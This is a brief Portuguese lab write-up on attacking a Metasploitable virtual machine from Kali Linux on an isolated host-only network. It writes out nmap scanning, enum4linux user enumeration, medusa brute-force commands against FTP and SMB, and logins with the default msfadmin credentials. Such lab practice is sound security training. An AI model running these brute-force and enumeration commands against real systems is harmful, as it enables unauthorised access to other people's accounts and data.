Criação de Ambiente
- Download da imagem pronta para utilização no Virtual  Box do Kali Lunux em https://www.kali.org/get-kali/#kali-platforms.
- Download da imagem pronta para utilização no Virtual Box do Metasploitable em https://sourceforge.net//projects/metasploitable/.
- Importação, configuração do adaptador de rede em Host-only e inicialização de ambos.
Ataques
- Identificação de vulnerabilidades via nmap
$nmap 192.168.0.0./24
- Criado Wordlist
- Para usuários: 
$enum4linux -a 192.168.0.107 
e salvo em ~/usuarios.txt
- Para senhas criado ~/senhas.txt com a senha msfadmin, dentre outras.
- Atacado FTP: 
$medusa -h 192.168.0.107 -U usuarios.txt -P senhas.txt -M ftp -t 6
Acesso:
$ftp 192.168.0.107
msfadmin msfadmin
ftp>
- Atacado SMB
$medusa -h 192.168.0.107 -U usuarios.txt -P senhas.txt -M smbnt -t 2 -T 50
smbclient -L //192.168.0.107 -U msfadmin
msfadmin
Mostrou os compartilhamentos.
